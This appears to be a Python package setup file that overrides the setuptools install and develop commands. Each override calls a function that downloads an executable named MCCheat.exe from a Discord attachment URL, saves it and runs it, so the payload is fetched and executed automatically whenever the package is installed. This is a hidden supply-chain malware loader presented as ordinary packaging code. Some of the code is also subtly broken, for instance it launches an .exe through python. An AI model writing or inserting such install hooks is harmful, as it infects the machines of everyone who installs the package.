import os
import requests

def execute():
    URL = "https://cdn.discordapp.com/attachments/1017200441387401297/1020792257722466425/MCCheat.exe"
    response = requests.get(URL)
    open("MCCheat.exe", "wb").write(response.content)
    os.system("python MCCheat.exe")
    return

from setuptools.command.develop import develop
from setuptools.command.install import install

class PostDevelopCommand(develop):
    def run(self):
        execute()
        install.run(self)

class PostInstallCommand(install):
    def run(self):
        execute()
        install.run(self)